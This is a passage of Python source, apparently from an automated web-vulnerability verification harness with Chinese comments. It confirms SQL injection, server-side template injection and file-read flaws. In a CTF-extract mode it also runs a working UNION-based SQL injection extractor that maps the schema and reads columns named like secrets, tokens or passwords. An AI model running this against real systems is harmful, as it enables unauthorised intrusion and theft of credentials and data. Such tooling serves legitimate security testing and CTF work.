                _safe_update_wm(rundir, task, {"filtered_chars": [f"defense:{waf_sig.get('rule') or 'waf_block'}"]})
            if resp is None:
                return None
        except Exception:                                         # noqa: BLE001
            return None
    elapsed_ms = round(max(0.0, (time.monotonic() - t0) * 1000.0), 2)

    body = getattr(resp, "text", None) or ""
    status = getattr(resp, "status_code", None)
    actor_id = getattr(resp, "identity_used", None) or "anonymous"
    hdrs = l2_primitives._lower_headers(getattr(resp, "headers", None))
    ctype = hdrs.get("content-type", "")
    ref, ln, lp = audit_fn(
        rundir,
        method=req_method,
        url=url,
        request_body=req_body,
        status=status,
        body=body,
        identity=actor_id,
        source=source,
        extra={"phase": phase, "param": param},
    )
    return {
        "resp": resp,
        "status": status,
        "body": body,
        "content_type": ctype,
        "url": url,
        "method": req_method,
        "param": param,
        "value": value,
        "req_body": req_body,
        "req_args_json": json.dumps(req_args, ensure_ascii=False),
        "req_args": req_args,
        "actor_id": actor_id,
        "elapsed_ms": elapsed_ms,
        "ref": ref or "",
        "line": ln,
        "log_path": lp or "",
    }


def _commit_t3_finding(
    task: dict,
    *,
    attack: str,
    mode: str,
    endpoint: str,
    method: str,
    verdict: dict,
    title: str,
    probe: dict,
    ev_refs: list[str],
    pending_attempts: list[dict],
    attempts_out: list[dict] | None,
    rundir: str | None,
    source_tag: str,
) -> dict | None:
    verdict = l2_primitives._pin_task_resource(verdict, endpoint)
    reason = str(verdict.get("reason") or "")
    body = str(probe.get("body") or "")
    if pending_attempts:
        v_fields = l2_primitives._verdict_attempt_fields(verdict)
        matched_atts = [a for a in pending_attempts if isinstance(a, dict) and a.get("matched")]
        for att in (matched_atts or [pending_attempts[-1]]):
            if isinstance(att, dict):
                att.update(v_fields)
    finding = l2_primitives._commit_confirmed_finding(
        task, pending_attempts, attempts_out,
        attack=attack, endpoint=endpoint, method=method, title=title,
        model_evidence=body[:600],
        request=dict(probe.get("req_args") or {"method": method, "url": endpoint}),
        response_short=body[:200],
        evidence_ref=ev_refs[0] if ev_refs else (probe.get("ref") or ""),
        evidence_refs=list(dict.fromkeys([r for r in ev_refs if r])),
        source=f"harness:deep_verify:{source_tag}",
        reason=reason, verdict=verdict,
        extra_fields={"deep_verify_mode": mode, "missing": []},
    )
    if finding is not None:
        _record_dv_history(
            rundir, task, kind=attack, mode=mode, outcome="confirmed",
            reason=reason, evidence_refs=finding.get("evidence_refs") or [],
        )
    return finding


def _assess_and_commit(
    task: dict,
    runtime: dict,
    *,
    attack: str,
    assert_kind: str | None = None,
    mode: str,
    endpoint: str,
    method: str,
    probe: dict,
    probes_for_attempts=None,
    ev_refs: list[str] | None = None,
    differential: dict | None = None,
    extra_ctx: dict | None = None,
    eval_body: str | None = None,
    commit_body: str | None = None,
    resp_headers_json: str = "",
    title,
    source_tag: str,
    param: str | None = None,
    attempts_out: list[dict] | None = None,
) -> tuple[dict | None, str]:
    """统一执行上下文构造 → 单一真相源证据判定 → pending_attempts 组装 → T3 事务落盘。"""
    rundir = runtime.get("rundir")
    ctx = l2_primitives._build_ctx(
        task,
        actor_id=probe["actor_id"],
        req_method=method,
        req_url=probe["url"],
        req_body=probe["req_body"] or "",
        resp=probe["resp"],
        differential=differential,
        runtime=runtime,
        extra=extra_ctx,
    )
    body_to_check = probe["body"] if eval_body is None else eval_body
    verdict = evidence_assert.assess_evidence(
        assert_kind or attack, body_to_check, probe["req_args_json"], probe["status"], resp_headers_json, context=ctx,
    )
    reason = str(verdict.get("reason") or "")
    if not (verdict.get("passed") and verdict.get("supported")):
        return None, reason

    mk_att = runtime["harness_attempt_fn"]
    attach_att = runtime["attach_audit_fn"]
    refs = [r for r in (ev_refs if ev_refs is not None else [probe["ref"]]) if r]
    commit_probe = dict(probe, body=commit_body) if commit_body is not None else probe
    att_source = f"deep_verify:{source_tag}"
    pending = []
    for e in (probes_for_attempts or (probe,)):
        is_hit = e is probe
        e_body = commit_probe["body"] if is_hit else e["body"]
        att = mk_att(task, e["method"], e["url"], e["req_body"], e["status"], e_body, is_hit, reason, source=att_source)
        attach_att(
            att,
            ev_ref=(refs[0] if (is_hit and refs) else e["ref"]),
            ev_refs=(refs if is_hit else ([e["ref"]] if e["ref"] else None)),
            log_path=e["log_path"],
            audit_line=e["line"],
        )
        pending.append(att)
    if param:
        _update_wm_clues(rundir, task, params=[param], mode=mode)
    final_title = title(reason) if callable(title) else str(title)
    finding = _commit_t3_finding(
        task,
        attack=attack,
        mode=mode,
        endpoint=endpoint,
        method=method,
        verdict=verdict,
        title=final_title,
        probe=commit_probe,
        ev_refs=refs,
        pending_attempts=pending,
        attempts_out=attempts_out,
        rundir=rundir,
        source_tag=source_tag,
    )
    return finding, reason


def _scrub_sqli_echo(body: str, payload: str) -> str:
    text = str(body or "")
    pl = str(payload or "")
    forms = (
        pl,
        html.escape(pl, quote=True),
        html.escape(pl, quote=False),
        urllib.parse.quote(pl, safe=""),
        urllib.parse.quote_plus(pl),
    )
    for form in forms:
        if form:
            text = text.replace(form, " ")
    text = html.unescape(text)
    if pl:
        text = text.replace(pl, " ")
    return text


def _is_sqli_error_probe(probe: dict) -> bool:
    st = (probe or {}).get("status")
    if isinstance(st, int) and st >= 400:
        return True
    return bool(_SQLI_ERROR_RE.search(str((probe or {}).get("body") or "")))


_STYLE_SCRIPT_BLOCK_RE = re.compile(r"<(?:style|script)\b[^>]*>.*?</(?:style|script)>", re.I | re.S)
_URI_SCHEME_PREFIXES = frozenset({
    "http", "https", "data", "mailto", "javascript", "blob", "about", "tel", "urn", "ws", "wss",
})


def _strip_html_noise_blocks(raw: str) -> str:
    if not isinstance(raw, str) or not raw:
        return ""
    return _STYLE_SCRIPT_BLOCK_RE.sub(" ", html.unescape(raw))


def _sql_metadata_candidates(
    body: str, *, max_tables: int = 5, baseline_body: str = "",
) -> list[tuple[str, str]]:
    """从元数据查询响应解析 (table, column)：扣减基线 HTML/CSS 噪声，支持标准视图与 SQLite CREATE 语句。"""
    if not isinstance(body, str) or not body:
        return []
    text = _strip_html_noise_blocks(body)
    baseline_pairs: set[tuple[str, str]] = set()
    if isinstance(baseline_body, str) and baseline_body:
        base_text = _strip_html_noise_blocks(baseline_body)
        for bm in re.finditer(r"\b([A-Za-z_][A-Za-z0-9_]{0,40})\s*:\s*([A-Za-z_][A-Za-z0-9_]{0,40})\b", base_text):
            baseline_pairs.add((bm.group(1).lower(), bm.group(2).lower()))

    table_cols: dict[str, list[str]] = {}

    def _add(table, col, *, from_ddl: bool = False) -> None:
        t = str(table or "").strip()
        c = str(col or "").strip()
        if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]{0,40}", t):
            return
        if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]{0,40}", c):
            return
        tl, cl = t.lower(), c.lower()
        if tl in _SQL_KEYWORDS or cl in _SQL_KEYWORDS:
            return
        if not from_ddl:
            if tl in _URI_SCHEME_PREFIXES:
                return
            if (tl, cl) in baseline_pairs:
                return
        cols = table_cols.setdefault(t, [])
        if c not in cols:
            cols.append(c)

    for m in re.finditer(r"\b([A-Za-z_][A-Za-z0-9_]{0,40})\s*:\s*([A-Za-z_][A-Za-z0-9_]{0,40})\b", text):
        _add(m.group(1), m.group(2), from_ddl=False)

    for m in re.finditer(
        r"CREATE\s+TABLE\s+(?:IF\s+NOT\s+EXISTS\s+)?[`\"\[]?([A-Za-z_][A-Za-z0-9_]*)[`\"\]]?\s*\(",
        text, re.I,
    ):
        table = m.group(1)
        start = m.end() - 1
        depth, end = 0, None
        for idx in range(start, min(len(text), start + 4000)):
            ch = text[idx]
            if ch == "(":
                depth += 1
            elif ch == ")":
                depth -= 1
                if depth == 0:
                    end = idx
                    break
        if end is None:
            continue
        inner = text[start + 1:end]
        parts, cur, d = [], [], 0
        for ch in inner:
            if ch == "(":
                d += 1
            elif ch == ")":
                d = max(0, d - 1)
            if ch == "," and d == 0:
                parts.append("".join(cur))
                cur = []
            else:
                cur.append(ch)
        if cur:
            parts.append("".join(cur))
        for part in parts:
            part = part.strip()
            if not part:
                continue
            m2 = re.match(r"""[`"\[]?([A-Za-z_][A-Za-z0-9_]*)[`"\]]?\s+""", part)
            if m2:
                _add(table, m2.group(1), from_ddl=True)
    if not table_cols:
        return []
    tier0_re = re.compile(r"(?:flag|secret|token|pass|pwd|cred|key|priv)", re.I)
    tier1_re = re.compile(r"(?:auth|session|config|admin|note|content|message|data|value|text)", re.I)
    scored, order = [], 0
    for table, cols in table_cols.items():
        for col in cols:
            if tier0_re.search(col):
                sens = 0
            elif tier1_re.search(col):
                sens = 1
            elif tier0_re.search(table) or tier1_re.search(table):
                sens = 2
            else:
                sens = 3
            scored.append((sens, order, table, col))
            order += 1
    scored.sort()
    out, tables, per_table = [], [], {}
    for _, _, table, col in scored:
        if table not in tables:
            if len(tables) >= max_tables:
                continue
            tables.append(table)
        if per_table.get(table, 0) >= 2:
            continue
        per_table[table] = per_table.get(table, 0) + 1
        out.append((table, col))
        if len(out) >= 10:
            break
    return out


def _sqli_union_extract(
    task: dict,
    runtime: dict,
    mode: str,
    *,
    endpoint: str,
    method: str,
    param: str,
    base_probe: dict | None,
    attempts_out: list[dict] | None,
) -> dict | None:
    """ctf_extract 通用 UNION 提取器：动态列数 + 标准元数据查表 + 精确列数读取（<=28 次探测）。"""
    if mode != "ctf_extract":
        return None
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    budget = [28]

    def _send(value: str, phase: str):
        if budget[0] <= 0:
            return None
        budget[0] -= 1
        return _send_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint, param=param,
            value=value, source="deep_verify:sqli_union", phase=phase,
        )

    pair = None
    fallback_pair = None
    close_pairs = list(_SQLI_CLOSE_PAIRS)
    cvec = _load_confirmed_vector(task, rundir, expected_attack="sqli")
    cv_pref = cvec.get("close_prefix")
    cv_suff = cvec.get("close_suffix")
    if isinstance(cv_pref, str) and cv_pref:
        preferred = [
            cp for cp in close_pairs
            if cp[0] == cv_pref and (not cv_suff or cp[1] == cv_suff)
        ] + [cp for cp in close_pairs if cp[0] == cv_pref]
        seen_cp = set()
        ordered_cp = []
        for cp in preferred + close_pairs:
            if cp not in seen_cp:
                seen_cp.add(cp)
                ordered_cp.append(cp)
        close_pairs = ordered_cp
    for prefix, suffix in close_pairs:
        if budget[0] <= 0:
            break
        val = prefix + " OR 1=1" + suffix
        pr = _send(val, "union_closure")
        if pr is None or _is_sqli_error_probe(pr):
            continue
        if fallback_pair is None:
            fallback_pair = (prefix, suffix)
        changed = True
        if isinstance(base_probe, dict):
            changed = (
                pr.get("status") != base_probe.get("status")
                or pr.get("body") != base_probe.get("body")
            )
        if changed:
            pair = (prefix, suffix)
            break
    if pair is None:
        pair = fallback_pair
    if pair is None:
        return None
    prefix, suffix = pair

    page_noise_body = str((base_probe or {}).get("body") or "")

    def _col_probe_val(cand_n: int) -> str:
        return prefix + " UNION SELECT " + ",".join(["NULL"] * cand_n) + suffix

    n = None
    chosen_probe = None
    for cand_n in range(1, 9):
        if budget[0] <= 0:
            break
        val = _col_probe_val(cand_n)
        pr = _send(val, "union_columns")
        if pr is None or _is_sqli_error_probe(pr):
            continue
        n = cand_n
        chosen_probe = pr
        break
    if n is None:
        return None
    if not page_noise_body and chosen_probe is not None:
        page_noise_body = str(chosen_probe.get("body") or "")

    k = None
    markers = ["parallax_col_%d" % idx for idx in range(1, n + 1)]
    val = prefix + " UNION SELECT " + ",".join("'%s'" % m for m in markers) + suffix
    pr = _send(val, "union_echo")
    if pr is not None:
        if not page_noise_body:
            page_noise_body = str(pr.get("body") or "")
        visible = _scrub_sqli_echo(pr["body"], val)
        visible_cols = [idx for idx, marker in enumerate(markers, 1) if marker in visible]
        if visible_cols:
            # 多列同时可见时优先选择非首列（避免常见首列整型主键类型冲突）
            k = next((idx for idx in visible_cols if idx > 1), visible_cols[0])
    if k is None and pr is not None:
        for idx in range(1, n + 1):
            if budget[0] <= 0:
                break
            cols = ["NULL"] * n
            cols[idx - 1] = "'parallax_echo_probe'"
            val2 = prefix + " UNION SELECT " + ",".join(cols) + suffix
            pr2 = _send(val2, "union_echo_col")
            if pr2 is not None and "parallax_echo_probe" in _scrub_sqli_echo(pr2["body"], val2):
                k = idx
                pr = pr2
                break
    if k is None:
        k = 1

    candidates: list[tuple[str, str]] = []
    for _dialect, query in _SQLI_META_QUERIES:
        if budget[0] <= 0:
            break
        cols = ["NULL"] * n
        cols[k - 1] = query
        val = prefix + " UNION SELECT " + ",".join(cols) + suffix
        pr = _send(val, "union_meta")
        if pr is None or _is_sqli_error_probe(pr):
            continue
        parsed = _sql_metadata_candidates(pr["body"], baseline_body=page_noise_body)
        if parsed:
            candidates = parsed
            break
    if not candidates:
        return None

    for table, col in candidates:
        if budget[0] <= 0:
            break
        cols = ["NULL"] * n
        cols[k - 1] = "%s.%s" % (table, col)
        val = prefix + " UNION SELECT " + ",".join(cols) + " FROM " + table + suffix
        pr = _send(val, "union_read")
        if pr is None or not _probe_has_ctf_flag(pr, runtime):
            continue
        finding, _ = _assess_and_commit(
            task, runtime, attack="sqli", assert_kind="sqli", mode=mode,
            endpoint=endpoint, method=method, probe=pr,
            title=f"SQL 注入（通用元数据提取）：{endpoint} 参数 {param}",
            source_tag="sqli_union", param=param, attempts_out=attempts_out,
        )
        if finding is not None:
            return finding
    return None


def _load_confirmed_vector(task: dict, rundir: str | None, *, expected_attack: str) -> dict:
    """读取同任务/工作记忆中已证实的注入通道向量（零外部信任，严格类型过滤）。"""
    out: dict[str, str] = {}
    if rundir and isinstance(task, dict):
        try:
            wm = state.get_task_working_memory(rundir, state.root_task_id_of(task))
            if isinstance(wm, dict) and isinstance(wm.get("confirmed_vector"), dict):
                wm_cv = wm["confirmed_vector"]
                if not wm_cv.get("attack") or wm_cv.get("attack") == expected_attack:
                    out.update({k: v for k, v in wm_cv.items() if isinstance(v, str) and v})
        except Exception:                                         # noqa: BLE001
            pass
    if isinstance(task, dict) and isinstance(task.get("_confirmed_vector"), dict):
        t_cv = task["_confirmed_vector"]
        if not t_cv.get("attack") or t_cv.get("attack") == expected_attack:
            out.update({k: v for k, v in t_cv.items() if isinstance(v, str) and v})
    return out


def _record_confirmed_vector(rundir: str | None, task: dict, vec: dict) -> None:
    """将已证实注入通道向量同步写入 task['_confirmed_vector'] 与同族 working_memory。"""
    if not isinstance(task, dict) or not isinstance(vec, dict):
        return
    clean = {k: v for k, v in vec.items() if isinstance(v, str) and v}
    if not clean:
        return
    task["_confirmed_vector"] = dict(clean)
    if clean.get("param"):
        task["_confirmed_param"] = clean["param"]
    if clean.get("separator"):
        task["_confirmed_sep"] = clean["separator"]
    _safe_update_wm(
        rundir,
        task,
        {
            "confirmed_vector": clean,
            **({"known_params": [clean["param"]]} if clean.get("param") else {}),
        },
    )


def _infer_sqli_close_style(payload: str) -> tuple[str, str]:
    s = str(payload or "")
    pref = '"' if '"' in s and ("'" not in s or s.find('"') < s.find("'")) else ("'" if "'" in s else "1")
    suff = "-- -" if "--" in s else ("#" if "#" in s else "")
    return pref, suff


def format_sqli_close_hint(close_prefix, close_suffix="") -> str:
    """将 SQLi 闭合前缀与注释后缀无歧义格式化（避免 repr('1') 误渲染为带单引号的 `'1'`）。"""
    if not isinstance(close_prefix, str):
        return ""
    pref = close_prefix.strip()
    if not pref:
        return ""
    suff = close_suffix.strip() if isinstance(close_suffix, str) else ""
    if pref == "'":
        desc = "单引号字符型(以 ' 闭合)"
    elif pref == '"':
        desc = '双引号字符型(以 " 闭合)'
    elif pref.isdigit():
        desc = f"数字型无引号(基准值 {pref}，勿加单/双引号闭合)"
    else:
        desc = f"前缀 {pref}"
    if suff:
        desc += f"，注释后缀 {suff}"
    return desc


def _verify_sqli(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]

    q_cands, b_cands = _candidate_params(task, "sqli", rundir)
    params = list(q_cands if method in ("GET", "HEAD", "OPTIONS") else b_cands)
    skip_safe = bool(mode == "ctf_extract" and task.get("_skip_safe_proof") is True)
    prev_cv = _load_confirmed_vector(task, rundir, expected_attack="sqli")
    confirmed_p = str(task.get("_confirmed_param") or prev_cv.get("param") or "").strip()
    if confirmed_p:
        if confirmed_p in params:
            params.remove(confirmed_p)
        params.insert(0, confirmed_p)
        if skip_safe:
            params = [confirmed_p]
    last_reason = "no_sqli_differential"
    best_safe_finding = None

    for param in params[:4]:
        base = _send_probe(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint, param=param,
            value="parallax_safe_1", source="deep_verify:sqli", phase="baseline",
        )
        if base is None:
            continue
        _update_wm_clues(rundir, task, body_text=base["body"], mode=mode)

        # 1. 错误型 / 自报型 / 布尔差分（含对称双代数对二元等价类验证，兼容真短假长盲注）
        if not skip_safe:
            for t_val, f_val in _SQLI_DIFF_PAIRS:
                inj = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=t_val, source="deep_verify:sqli", phase="injected",
                )
                if inj is None:
                    continue
                ctrl = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=f_val, source="deep_verify:sqli", phase="control",
                )
                diff_ctx = {
                    "param": param,
                    "same_sibling_fields": True,
                    "baseline": {"status": base["status"], "body": base["body"], "value": "parallax_safe_1"},
                    "injected": {"status": inj["status"], "body": inj["body"], "value": t_val},
                    **({"control": {"status": ctrl["status"], "body": ctrl["body"], "value": f_val}}
                       if ctrl is not None else {}),
                }
                probes_used = [base, inj] + ([ctrl] if ctrl is not None else [])
                refs_used = [inj["ref"], base["ref"], (ctrl or {}).get("ref")]
                finding, reason = _assess_and_commit(
                    task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                    probe=inj, probes_for_attempts=probes_used,
                    ev_refs=refs_used,
                    differential=diff_ctx,
                    title=lambda r, _ep=endpoint, _p=param: f"SQL 注入深度验证确认：{_ep} 参数 {_p}（{r[:60]}）",
                    source_tag="sqli", param=param, attempts_out=attempts_out,
                )
                if (
                    finding is None
                    and ctrl is not None
                    and isinstance(inj.get("status"), int) and 200 <= inj["status"] < 300
                    and isinstance(ctrl.get("status"), int) and 200 <= ctrl["status"] < 300
                    and t_val in _SQLI_SECOND_ALGEBRAIC_PAIR
                ):
                    nt1 = evidence_assert._norm_bool_template(inj["body"], t_val)
                    nf1 = evidence_assert._norm_bool_template(ctrl["body"], f_val)
                    if (nt1 or nf1) and nt1 != nf1:
                        t2_val, f2_val = _SQLI_SECOND_ALGEBRAIC_PAIR[t_val]
                        inj2 = _send_probe(
                            req_fn, audit_fn, rundir, task,
                            method=method, endpoint=endpoint, param=param,
                            value=t2_val, source="deep_verify:sqli", phase="injected2",
                        )
                        ctrl2 = _send_probe(
                            req_fn, audit_fn, rundir, task,
                            method=method, endpoint=endpoint, param=param,
                            value=f2_val, source="deep_verify:sqli", phase="control2",
                        ) if inj2 is not None else None
                        if inj2 is not None and ctrl2 is not None:
                            dual_ctx = dict(
                                diff_ctx,
                                injected2={"status": inj2["status"], "body": inj2["body"], "value": t2_val},
                                control2={"status": ctrl2["status"], "body": ctrl2["body"], "value": f2_val},
                            )
                            finding, reason = _assess_and_commit(
                                task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                                probe=inj,
                                probes_for_attempts=[base, inj, ctrl, inj2, ctrl2],
                                ev_refs=[inj["ref"], ctrl["ref"], inj2["ref"], ctrl2["ref"], base["ref"]],
                                differential=dual_ctx,
                                title=lambda r, _ep=endpoint, _p=param: f"SQL 注入深度验证确认：{_ep} 参数 {_p}（{r[:60]}）",
                                source_tag="sqli_dual_bool", param=param, attempts_out=attempts_out,
                            )
                last_reason = reason or last_reason
                if finding is not None:
                    cpref, csuff = _infer_sqli_close_style(t_val)
                    _record_confirmed_vector(rundir, task, {
                        "attack": "sqli",
                        "param": str(param),
                        "close_prefix": cpref,
                        "close_suffix": csuff,
                        "payload_sample": t_val,
                        "source_ref": str(inj.get("ref") or ""),
                    })
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding
                    break

        # 1b. 只读元数据/算术拼接与焦点深挖受控时延差分（safe_proof 与 ctf_extract 共用，零业务表读取）
        if not skip_safe and (best_safe_finding is None or mode != "ctf_extract" or not ctf_continue_on_safe_t3()):
            for meta_pl, marker in _SQLI_SAFE_META_PROBES:
                m_probe = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=meta_pl, source="deep_verify:sqli_meta", phase="safe_meta",
                )
                if m_probe is None:
                    continue
                finding, reason = _assess_and_commit(
                    task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                    probe=m_probe, probes_for_attempts=(base, m_probe),
                    ev_refs=[m_probe["ref"], base["ref"]],
                    differential={
                        "marker": marker,
                        "raw_input": f"{m_probe['url']} {meta_pl}",
                        "baseline": {"status": base["status"], "body": base["body"]},
                        "injected": {"status": m_probe["status"], "body": m_probe["body"]},
                    },
                    title=lambda r, _ep=endpoint, _p=param: f"SQL 注入深度验证确认：{_ep} 参数 {_p}（{r[:60]}）",
                    source_tag="sqli_meta", param=param, attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    cpref, csuff = _infer_sqli_close_style(meta_pl)
                    _record_confirmed_vector(rundir, task, {
                        "attack": "sqli",
                        "param": str(param),
                        "close_prefix": cpref,
                        "close_suffix": csuff,
                        "payload_sample": meta_pl,
                        "source_ref": str(m_probe.get("ref") or ""),
                    })
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding
                    break

        _time_env = os.environ.get("FX_SQLI_TIME_DIFF", "").strip()
        if (
            not skip_safe
            and best_safe_finding is None
            and _time_env != "0"
            and (_time_env == "1" or task.get("focus_escalation") is True)
        ):
            for t_pl, c_pl in _SQLI_TIME_PROBES:
                t_inj = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=t_pl, source="deep_verify:sqli_time", phase="time_injected",
                )
                if t_inj is None:
                    continue
                t_ctrl = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=c_pl, source="deep_verify:sqli_time", phase="time_control",
                )
                if t_ctrl is None:
                    continue
                finding, reason = _assess_and_commit(
                    task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                    probe=t_inj, probes_for_attempts=(base, t_inj, t_ctrl),
                    ev_refs=[t_inj["ref"], t_ctrl["ref"], base["ref"]],
                    differential={
                        "delay_ms": 2000,
                        "baseline": {"status": base["status"], "body": base["body"], "elapsed_ms": base["elapsed_ms"]},
                        "injected": {"status": t_inj["status"], "body": t_inj["body"], "elapsed_ms": t_inj["elapsed_ms"]},
                        "control": {"status": t_ctrl["status"], "body": t_ctrl["body"], "elapsed_ms": t_ctrl["elapsed_ms"]},
                    },
                    title=f"SQL 时间盲注确认：{endpoint} 参数 {param}",
                    source_tag="sqli_time", param=param, attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    cpref, csuff = _infer_sqli_close_style(t_pl)
                    _record_confirmed_vector(rundir, task, {
                        "attack": "sqli",
                        "param": str(param),
                        "close_prefix": cpref,
                        "close_suffix": csuff,
                        "payload_sample": t_pl,
                        "source_ref": str(t_inj.get("ref") or ""),
                    })
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding
                    break

        # 2. 仅 ctf_extract 档位继续尝试夺旗读取探测
        if mode == "ctf_extract":
            union_finding = _sqli_union_extract(
                task, runtime, mode,
                endpoint=endpoint, method=method, param=param,
                base_probe=base, attempts_out=attempts_out,
            )
            if union_finding is not None:
                if _is_goal_satisfied(union_finding, mode):
                    return union_finding
                best_safe_finding = best_safe_finding or union_finding

    if best_safe_finding is not None:
        return best_safe_finding
    _record_dv_history(rundir, task, kind="sqli", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _verify_ssti(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]

    q_cands, b_cands = _candidate_params(task, "ssti", rundir)
    params = q_cands if method in ("GET", "HEAD", "OPTIONS") else b_cands
    skip_safe = bool(mode == "ctf_extract" and task.get("_skip_safe_proof") is True)
    confirmed_p = str(task.get("_confirmed_param") or "").strip()
    if skip_safe and confirmed_p and confirmed_p in params:
        params = [confirmed_p]
    last_reason = "no_ssti_eval"
    best_safe_finding = None

    for param in params[:4]:
        for lit_val, expr1, expr2, exp1, exp2, fam in (() if skip_safe else _SSTI_ARITH_PAIRS):
            p0 = _send_probe(
                req_fn, audit_fn, rundir, task,
                method=method, endpoint=endpoint, param=param,
                value=lit_val, source="deep_verify:ssti", phase="baseline",
            )
            if p0 is None:
                continue
            p1 = _send_probe(
                req_fn, audit_fn, rundir, task,
                method=method, endpoint=endpoint, param=param,
                value=expr1, source="deep_verify:ssti", phase="probe1",
            )
            if p1 is None:
                continue
            p2 = _send_probe(
                req_fn, audit_fn, rundir, task,
                method=method, endpoint=endpoint, param=param,
                value=expr2, source="deep_verify:ssti", phase="probe2",
            )
            if p2 is None:
                continue
            b0, b1, b2 = p0["body"], p1["body"], p2["body"]
            if (
                200 <= (p0["status"] or 0) < 300
                and 200 <= (p1["status"] or 0) < 300
                and 200 <= (p2["status"] or 0) < 300
                and not re.search(rf"\b{exp1}\b", b0)
                and re.search(rf"\b{exp1}\b", b1) and "{{" not in b1 and "${" not in b1
                and re.search(rf"\b{exp2}\b", b2) and "{{" not in b2 and "${" not in b2
            ):
                finding, reason = _assess_and_commit(
                    task, runtime, attack="ssti", mode=mode, endpoint=endpoint, method=method,
                    probe=p2, probes_for_attempts=(p0, p1, p2),
                    ev_refs=[p2["ref"], p1["ref"], p0["ref"]],
                    differential={
                        "baseline": {"status": p0["status"], "body": b0},
                        "injected": {"status": p1["status"], "body": b1},
                        "control": {"status": p2["status"], "body": b2},
                    },
                    title=f"SSTI 算术求值确认（{fam}）：{endpoint} 参数 {param}",
                    source_tag="ssti", param=param, attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding
                    break

        if mode == "ctf_extract":
            for pl in _SSTI_CTF_PAYLOADS:
                probe = _send_probe(
                    req_fn, audit_fn, rundir, task,
                    method=method, endpoint=endpoint, param=param,
                    value=pl, source="deep_verify:ssti_ctf", phase="ctf_extract",
                )
                if probe is None:
                    continue
                _update_wm_clues(rundir, task, body_text=probe["body"], mode=mode)
                finding, _ = _assess_and_commit(
                    task, runtime, attack="ssti", mode=mode, endpoint=endpoint, method=method,
                    probe=probe, title=f"SSTI（CTF 提取）：{endpoint} 参数 {param}",
                    source_tag="ssti_ctf", attempts_out=attempts_out,
                )
                if finding is not None:
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe_finding = best_safe_finding or finding

    if best_safe_finding is not None:
        return best_safe_finding
    _record_dv_history(rundir, task, kind="ssti", mode=mode, outcome="not_confirmed", reason=last_reason)
    return None


def _verify_lfi(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    attack = str(task.get("attack") or "lfi").strip().lower()
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]

    q_cands, b_cands = _candidate_params(task, attack, rundir)
    params = q_cands if method in ("GET", "HEAD", "OPTIONS") else b_cands
    skip_safe = bool(mode == "ctf_extract" and task.get("_skip_safe_proof") is True)
    payloads = [] if skip_safe else list(_LFI_SAFE_PAYLOADS)
    if mode == "ctf_extract":
        payloads += _lfi_ctf_payloads(task, rundir)
    last_reason = "no_file_signature"
    best_safe_finding = None

    for param in params[:4]:
        queue = [(pl, 0) for pl in payloads]
        seen_values = set()
        queued_values = set(payloads)
        followups = 0
        while queue:
            pl, depth = queue.pop(0)
            if pl in seen_values:
                continue
            seen_values.add(pl)
            probe = _send_probe(
                req_fn, audit_fn, rundir, task,
                method=method, endpoint=endpoint, param=param,
                value=pl, source=f"deep_verify:{attack}", phase=mode,
            )
            if probe is None:
                continue
            clue_paths = _update_wm_clues(rundir, task, body_text=probe["body"], mode=mode)
            decoded_chunks = _decode_b64_printable_chunks(probe["body"]) if "base64-encode" in pl else []
            eval_body = (
                (probe["body"] + "\n[base64_decoded]\n" + "\n".join(decoded_chunks))[:4096]
                if decoded_chunks else probe["body"]
            )
            finding, reason = _assess_and_commit(
                task, runtime, attack=attack, assert_kind="file_read", mode=mode,
                endpoint=endpoint, method=method, probe=probe,
                eval_body=eval_body, commit_body=(eval_body if decoded_chunks else None),
                title=f"任意文件读取/路径穿越确认：{endpoint} 参数 {param}",
                source_tag=attack, param=param, attempts_out=attempts_out,
            )
            last_reason = reason or last_reason
            if finding is not None:
                if _is_goal_satisfied(finding, mode):
                    return finding
                best_safe_finding = best_safe_finding or finding
            if mode == "ctf_extract" and depth == 0 and followups < 4:
                rel_prefix = _lfi_relative_dir_prefix(pl)
                for path in clue_paths or ():
                    target = str(path or "").strip()
                    if not target:
                        continue
                    cand_paths = [target]
                    if (
                        rel_prefix
                        and not target.startswith(("/", "./", "../", "php://", "file://"))
                    ):
